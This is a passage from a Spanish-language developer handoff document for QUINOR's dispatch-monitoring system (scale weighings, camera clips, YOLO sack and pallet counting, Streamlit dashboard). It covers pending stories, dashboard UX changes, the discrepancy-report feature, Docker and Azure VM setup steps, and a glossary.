eventos, la perdida solo con faltantes confirmados, y que la columna Pendiente
agrupe pendiente, pendiente de analisis y sin clip. Las cuatro estan en
`despacho/api/app/reportes.py` y se cambian ahi. Tampoco se probo con datos de
planta: la evidencia es contra la API y una MariaDB reales con una semana
sembrada.

**Mejora de UX del dashboard (15/11/2026).** Falta verla contra el entorno real,
probarla con un supervisor y decidir donde se muestran las lecturas previas de
bascula sin pesada posterior. La lista completa esta al final del apartado
"Mejora de UX del dashboard" de la seccion 13.

**HU-17, cola de tareas.** Redis ya esta en el compose. El codigo esta preparado
para que solo cambie quien llama.

**HU-19, reentrenamiento.** `yolo/sim/entrenar.py` y `validar.py` ya existen. La
tabla `modelo_version` tambien. Falta el dataset de planta: lo que hay es
sintetico, y el reporte de validacion lo dice con todas las letras.

**Conteo por pallets (13/11/2026), adelanto de HU-19.** Con el primer video real
de la rampa (camara alta y lejana) los sacos sueltos no se detectan: ocupan unos
pocos pixeles. Se entreno en Google Colab un modelo `pallet` + `person`
(`modelos/pallets.pt`, etiquetado automatico con YOLO-World) y el servicio YOLO
gano un segundo modo, `YOLO_MODO_CONTEO=pallets`: cuenta los pallets que llegan
a `ZONA_PALLETS` y estima sacos = pallets x 40. El contrato no cambia para el
grabador (`sacos_contados` y `diferencia_sacos` siguen ahi) y agrega
`modo_conteo`, `pallets_contados` y `sacos_por_pallet`. Detalle y reglas en
`despacho/yolo/README.md`. Pendiente: calibrar `ZONA_PALLETS` con un clip real,
medir la precision contra un conteo manual, y decidir si el dashboard muestra
"pallets" ademas de sacos. Las etiquetas del modelo son automaticas: para
reportar metricas en la tesis hay que corregirlas a mano y reentrenar.

### Pendientes que dependen de QUINOR, no del desarrollo

1. **Clave de un proveedor de vision-lenguaje** (Anthropic u OpenAI). Todo esta
   probado contra un stub que habla el mismo dialecto.
2. **Datos del relay SMTP corporativo.** Probado contra mailpit y contra un
   servidor SMTP real de pruebas.
3. **Dataset de sacos reales de yute** para HU-19. El modelo actual se entreno
   con video sintetico.
4. **Acceso a planta** para las camaras y la bascula reales.

---

## 13. Como trabajar en la siguiente sesion

1. Leer este archivo.
2. Leer el `README.md` del servicio que se vaya a tocar. Cada uno explica sus
   decisiones y sus trampas.
3. Mirar el `reporte_coverage.txt` de ese servicio: dice contra que corre la
   suite y que encontro.
4. Confirmar el estado en el Excel, hoja `Historias`. La columna Estado es la
   que manda, y el Resumen se recalcula solo.
5. Al terminar una historia: actualizar el Excel (Estado a DONE, Avance a 1, y
   las observaciones con lo aprendido), el `reporte_coverage.txt`, el README del
   servicio, y **este archivo**.

### Como pedir el trabajo

El proyecto viene funcionando con un patron que conviene mantener: **una
historia por sesion**, con el criterio de aceptacion a la vista y verificacion de
punta a punta antes de darla por cerrada. Las historias se cerraron ejecutando el
sistema de verdad, no solo pasando pruebas unitarias: modelo entrenado sobre
video real, correo llegando a un buzon real, capturas del dashboard.

### El entorno de desarrollo

```bash
cd despacho/api
cp .env.example .env     # y rellenar: DATABASE_URL de Lightsail y MINIO_* del bucket S3
docker compose up -d --build
```

Compose lee solo, sin nombrarlo, `docker-compose.override.yml`, que adapta el
entorno a la nube:

- **Apaga la MariaDB local** (perfil `mysql-local`): la base es la de Lightsail.
  `api`, `grabador` y `notificaciones` ya no la esperan (`required: false`).
- **Apaga el MinIO local** (perfil `minio-local`): los clips van a S3. Ademas la
  imagen `minio/minio` ya no esta en Docker Hub desde septiembre de 2026; si
  hiciera falta volver a el, el override usa `cgr.dev/chainguard/minio`.
- **Monta `./certs`** con el certificado de AWS en los servicios que hablan con
  la base.

Quedan 13 servicios encendidos, entre ellos los simuladores que sustituyen a la
planta: bascula Modbus, ERP falso, dos camaras publicando por RTSP, mailpit en
`localhost:8025` para leer los correos, y el stub del proveedor de IA. Redis
espera a HU-17 (perfil `sprint2`).

**Dashboard "sala de control" (05/11/2026).** Tema oscuro en
`despacho/api/.streamlit/config.toml` y estilos en `ESTILO` de
`dashboard/app.py`. La bandeja muestra un evento por tarjeta, con la barra de
pasos Pesada, Video, Conteo y Analisis, y un boton Revisar que abre su detalle;
la tabla sigue en "Ver como tabla". La pesada marca los pasos Orden, Carga y
Pesaje, el reloj de carga avanza solo (`st.fragment(run_every=1)`) y el
ingreso manual avisa antes de registrar si se generara un evento. Los textos de
la interfaz van en registro formal (usted) y con tildes. Las pestanas se llaman
Eventos, Registro de pesada, Órdenes, Cámaras, Estado del sistema, Tolerancias,
Tokens de acceso y Usuarios. **Desde el 15/11/2026 ya no son pestanas sino
pantallas de un menu lateral** (ver "Mejora de UX del dashboard", mas abajo).

### Mejora de UX del dashboard (15/11/2026)

Salio de una critica de diseno de las pantallas. Lo que sigue es lo que una
sesion nueva necesita saber; el detalle, funcion por funcion, esta en
`despacho/api/docs/ux/CAMBIOS_UX_20261115.md`, y el manual con capturas en
`despacho/api/docs/MANUAL_DE_USUARIO.md`.

**Que cambio, en orden de importancia**

1. **Ya no hay pestanas.** Las ocho pestanas (`st.tabs`) son un menu lateral de
   tres grupos con `st.navigation`: Operacion (Eventos, Registro de pesada,
   Ordenes), Monitoreo (Camaras, Estado del sistema) y Administracion
   (Tolerancias, Tokens de acceso, Usuarios). Solo se ejecuta la pantalla
   abierta; antes cada clic volvia a pedir a la API los datos de las ocho.
   Donde este archivo o un README digan "la pestana X", es la pantalla X.
2. **El evento tiene pagina propia** (`_pagina_del_evento`), con Volver,
   Anterior y Siguiente, y la clasificacion al lado del video. Antes se abria
   en un desplegable al final de la bandeja.
3. **La pesada va por pasos** (orden, carga, pesaje) que se abren de uno en
   uno. Con bascula se lee primero y se registra despues.
4. **Endpoint nuevo: `POST /pesadas/lectura-previa`.** Lee la bascula y dice si
   la pesada generaria un evento, sin registrar nada. Es el unico cambio en la
   API. No esta en el Excel del backlog, por decision del responsable.
5. **Bandeja:** filtros a la vista, paginacion en el pie y los eventos en filas
   con cabecera (severidad, orden, diferencia en kg en grande, hallazgo y
   proceso), como en el prototipo. El hallazgo dice si es posible sustitucion,
   faltan sacos o el conteo esta pendiente.
6. **Confirmaciones** (`_confirmar`, con `st.dialog`) antes de revocar un
   token, cambiar un rol, desactivar un usuario o cambiar una tolerancia.
7. **Tolerancias en una tabla**; se edita un producto cada vez. **Ingreso en
   dos mitades** (panel de marca y formulario), como en el prototipo.
8. **Textos:** tildes y trato de usted en la interfaz, sin jerga. Los
   comentarios del codigo siguen sin tildes.
9. **Todo el contenido va en tarjetas blancas**, como en el prototipo. En una
   pantalla nueva se usan `_tarjeta(clave)` y `_tabla(...)`, no
   `st.container(border=True)` ni `st.dataframe`. Los campos son blancos porque
   `secondaryBackgroundColor` es blanco en `.streamlit/config.toml`.

**Decisiones que no hay que deshacer**

- **Cada lectura previa de la bascula deja una fila en `auditoria`**
  (`accion = 'lectura_previa'`). La pesada con bascula era atomica; con la
  lectura previa alguien puede ver un faltante antes de que exista la pesada y
  no registrarla. El rastro es lo que lo hace visible. Quitarlo "porque es solo
  una consulta" reabre el hueco.
- **Al registrar, la API vuelve a leer la bascula.** El peso nunca viaja desde
  el navegador, ni el de la lectura previa.
- **El peso del ingreso manual empieza vacio.** Venia precargado con el peso
  esperado de la orden, justo el valor que esconde un faltante.
- **La diferencia de peso de un evento va en rojo, falte o sobre.** Con
  `delta_color="inverse"` fijo, un faltante salia en verde.
- **La cabecera lee `GET /salud`.** Antes decia "En linea" siempre. Distingue
  `error` (rojo, "con falla") de `advertencia` (ambar; la bascula en movimiento
  no es una falla) y guarda la respuesta 20 segundos, porque `/salud` sondea de
  verdad la bascula y el ERP en cada llamada.
- **Elegir un rol en la lista no lo aplica:** hay que pulsar "Aplicar rol" y
  confirmar.
- **El dashboard no repite reglas de la API.** La tolerancia efectiva, las
  transiciones de estado y si una pesada genera evento los calcula la API.

**Trampas de Streamlit que costaron tiempo**

- **El dashboard corre en Python 3.11** (imagen `python:3.11-slim`). Probar con
  una version posterior deja pasar sintaxis que en el contenedor no arranca
  (f-strings con comillas anidadas). Compilar y probar siempre con 3.11.
- En Windows, Docker no avisa al contenedor de que un archivo montado cambio:
  el dashboard seguia sirviendo el codigo anterior. El compose arranca ahora con
  `--server.fileWatcherType=poll`. Tras cambiar el comando o la API,
  `docker compose up -d --force-recreate api dashboard`.
- Un control que no se dibuja en una pasada pierde su valor. Los filtros de la
  bandeja se conservan con `_conservar_filtros`, llamado desde el programa.
- Dentro de un `st.form` no hay redibujado mientras se escribe: por eso no hay
  contador en vivo en la justificacion.
- `AppTest` 1.41 no simula el clic en `st.navigation`, el redibujado parcial de
  `st.dialog` ni el valor de `st.pills`. Los scripts de `docs/ux/` lo imitan.

**Como se comprueba**

- `docs/ux/verificar_*.py`: tres scripts con `AppTest` y una API simulada (109
  comprobaciones). No estan en `tests/` porque no corren contra cosas reales.
- `docs/ux/capturar.py`: levanta `docs/ux/api_simulada.py` y el dashboard, lo
  recorre con un navegador sin ventana y guarda 13 capturas. Es la unica
  comprobacion visual que hay: encontro cinco defectos de disposicion que las
  pruebas no veian (un peso que pisaba un aviso, una fecha partida en dos
  lineas, una columna fuera de pantalla).
- La suite de `api` quedo en 620 pruebas y 100 % tras anadir 13 del endpoint
  nuevo. Se midio con MariaDB 10.11 local, fuera del `docker compose` oficial:
  `reporte_coverage.txt` no se regenero.

**Lo que falta de esta mejora**

- **Verlo contra el entorno real.** Todo se comprobo con datos simulados.
- **Prueba con un supervisor.** El guion esta en
  `docs/ux/PRUEBA_CON_SUPERVISOR.md`.
- **Las lecturas previas sin pesada posterior no se ven en ninguna pantalla.**
  Hoy solo con una consulta SQL (esta en el registro de cambios). Falta decidir
  donde mostrarlas.
- **Los canales de aviso por severidad no se editan**: la API no lo ofrece
  (queda para HU-10). La pantalla los muestra en texto.
- **Las capturas `hu*.png` de `docs/`** son evidencia de cada historia y
  muestran las pantallas anteriores. No se tocaron.
- **AKS:** el codigo va dentro de la imagen. Hay que reconstruir y publicar la
  imagen de `api` (la usa tambien el dashboard) para ver los cambios alli.
- **No se hizo commit** de nada de esto.

### Reporte de discrepancias (04/12/2026)

HU-15 de la hoja Backlog del Excel; en el codigo y los README es la **HU-14**
(numeracion del documento funcional, apartado 2). Primera historia entregada
despues del MVP.

- **Prototipo primero.** Se diseno en Figma ("QUINOR - HU-15 Reportes PDF y
  Excel": pantalla, PDF A4, estructura del Excel y estados) con el look & feel
  del 15/11/2026, y se construyo siguiendolo.
- **API:** `GET /reportes/discrepancias` (vista previa en JSON),
  `GET /reportes/discrepancias.pdf` y `.xlsx`. Parametros `desde`, `hasta` y
  `turno`; sin fechas, la ultima semana completa de lunes a domingo. Solo pide
  autenticacion: el gerente entra con el rol Consulta.
- **Tres consultas por reporte** sea cual sea el periodo (convencion 9), con su
  prueba que cuenta sentencias. Agrupar se hace en Python.
- **Codigo:** `app/reportes.py` (periodo, turnos, agregados), `app/reportes_archivos.py`
  (PDF con reportlab, Excel con openpyxl y grafico nativo), `panel_de_reportes`
  en `dashboard/app.py` (menu nuevo **Analisis**, grafico con altair).
- **Dependencias nuevas:** `reportlab==4.2.5` y `openpyxl==3.1.5` en
  `requirements.txt`; `pypdf==5.1.0` en `requirements-dev.txt` (las pruebas leen
  el texto del PDF). **Hay que reconstruir la imagen de `api`** (la usa tambien el
  dashboard) para que el contenedor las tenga.
- **Pruebas:** `tests/test_reportes.py`, 51 pruebas. Evidencia de punta a punta en
  `docs/hu15_*.png`, sacada con `docs/hu15/capturar_hu15.py`: API con uvicorn,
  MariaDB real con una semana sembrada (`docs/hu15/sembrar_semana_demo.py`),
  dashboard real y descarga del PDF y el Excel pulsando los botones.
- **Manual:** seccion 9 de `docs/MANUAL_DE_USUARIO.md`.

### El entorno de desarrollo (continuacion)

**Videos reales sin camaras.** Las camaras simuladas publican en bucle los
videos que haya en `despacho/api/videos/rampa-01` y `rampa-02` (o en la carpeta
de `CAMERA_VIDEOS_DIR`); sin videos, las barras de colores de siempre. Todo el
resto del sistema los trata como una camara de planta. Uso y advertencias en
`despacho/api/videos/LEEME.md`; los videos no van a Git.

Para volver a la base y al almacen locales, sin nube:

```bash
docker compose --profile mysql-local --profile minio-local up -d
```

y apuntar `DATABASE_URL` a `mysql:3306` y `MINIO_*` a `minio:9000` (los valores
de `.env.example`).

**El `.env` no esta en Git** (lo ignora `.gitignore`): tiene las claves de la
base, del bucket y del correo. Se pasa a mano y por un medio privado. Si se crea
o edita en Windows y se lleva a Linux, quitarle los fines de linea de Windows:
`sed -i 's/\r$//' .env`.

**No encender dos instalaciones contra la misma base.** Los dos grabadores
tomarian los mismos eventos y cada uno recortaria video de su propio buffer.
Para trabajar en paralelo, una base aparte en la misma instancia de Lightsail
(`CREATE DATABASE ...` y `desplegar_lightsail.ps1 -Base ...`) y un bucket aparte
(si no, el clip del evento 1 de uno pisa el del otro).

La MariaDB del compose (imagen `mariadb:10.11`) se adopto el 19/09/2026 para
desarrollar con el mismo motor del hosting `vallesol.pe`. Al pasar a Lightsail
la base real volvio a ser MySQL 8; la MariaDB queda como opcion local y las
suites siguen pasando en los dos motores.

### Entorno en la nube: maquina virtual de Azure

Para mostrar el sistema sin depender de una PC encendida, corre tambien en una
maquina virtual de Azure for Students, contra la misma base y el mismo bucket.

| Dato | Valor |
|---|---|
| Maquina | `quinor-vm`, grupo de recursos `quinor-rg`, East US 2 |
| Tamano | Standard D4s_v3: 4 vCPU, 16 GB, unos 0,19 USD por hora encendida |
| Sistema | Ubuntu Server 24.04 LTS, disco SSD estandar de 64 GB |
| Usuario | `azureuser`, entra solo con la clave SSH `quinor-vm_key.pem` |
| Red | Solo el puerto 22 abierto. El dashboard se abre por tunel SSH |
| Apagado automatico | 04:00 UTC (23:00 en Lima), todos los dias |
| Credito | 100 USD de Azure for Students, vence el 01/12/2026; renovable si se sigue siendo estudiante |

El proyecto esta en `~/quinor`, clonado de GitHub. El `.env` se copio con
`scp`. Los contenedores arrancan solos al encender la maquina.

```powershell
# Desde la PC: tunel para abrir el dashboard en http://localhost:8501
ssh -i $HOME\.ssh\quinor-vm_key.pem -L 8501:localhost:8501 -L 8000:localhost:8000 -L 8025:localhost:8025 azureuser@IP_PUBLICA
```

```bash
# En la maquina: traer cambios de GitHub y reconstruir
cd ~/quinor && git pull && cd despacho/api && docker compose up -d --build
```

- **La IP publica cambia** cada vez que se enciende: mirarla en el portal.
- **Azure corta en silencio las conexiones TCP ociosas a los 4 minutos.** Una
  conexion del pool hacia Lightsail que pasaba ese tiempo sin uso quedaba muerta
  sin saberlo, y la siguiente consulta se colgaba (en el dashboard,
  `httpx.ReadTimeout` al abrir Usuarios). Desde el 05/11/2026 `api`, `grabador`
  y `notificaciones` reciclan sus conexiones a los 240 s y PyMySQL tiene limites
  de tiempo (`RECICLAR_SEGUNDOS` y `LIMITES_DE_CONEXION` en cada `crear_motor`).
  No subir el reciclado por encima de 4 minutos.
- **El stub del proveedor de IA escuchaba solo en 127.0.0.1** dentro de su
  contenedor, y el servicio `vlm` recibia `Connection refused`: los eventos
  quedaban en Pendiente de analisis y sin fotogramas. Desde el 05/11/2026
  `sim/vlm_stub.py` escucha en `0.0.0.0` cuando corre como servicio.
- **La descripcion fallida no se reintentaba.** Cuando el proveedor falla, la
  severidad de la regla se guarda igual y el evento queda en Pendiente de
  analisis; el reintento solo buscaba eventos sin severidad, asi que nunca los
  volvia a tomar. Desde el 05/11/2026 `pendientes_de_interpretar` toma tambien
  los que estan en Pendiente de analisis (prueba en `test_interpretacion.py`).
- **Sin GPU, YOLO tarda mas que el video.** Un clip de 9 minutos tomo unos 13
  minutos en la D4s_v3. El grabador espera `YOLO_TIMEOUT_SECONDS` (600 por
  defecto); en esta maquina conviene 2400 en el `.env`, o subir
  `YOLO_FRAME_STRIDE`. Si el grabador se cansa de esperar, YOLO sigue
  analizando igual: reiniciar `yolo` antes de reintentar evita analisis dobles.
- Apagada, la maquina no cobra procesador, solo el disco (unos 5 USD al mes).
- Para mostrarla a alguien sin tunel, abrir el puerto 8501 en Redes **solo para
  su IP**, y borrar la regla despues. No abrir 3306, 8000 ni 8025.
- Antes del 01/12/2026, renovar el credito o asumir que la maquina se apaga.

---

## 14. Glosario rapido

| Termino | Que es |
|---|---|
| Evento | Discrepancia entre peso real y esperado que supero la tolerancia |
| Clip | Recorte de video de la ventana de esa carga, en el bucket S3 |
| Buffer | Video continuo de las ultimas 72 h, en disco local |
| Fotograma clave | Imagen elegida por lo que ocurre en ella (saco saliente, pico de personas) |
| Severidad | Alta, Media o Baja segun RN-04. La calcula una regla, no el modelo |
| `severidad_ia` | La que propuso el modelo. Se guarda para medir concordancia |
| Id temporal | Numero que el rastreador da a una persona **dentro de un clip**. No identifica a nadie |
| Sacos salientes | Sacos que cruzan la linea hacia fuera del camion. Senal fuerte de hurto |
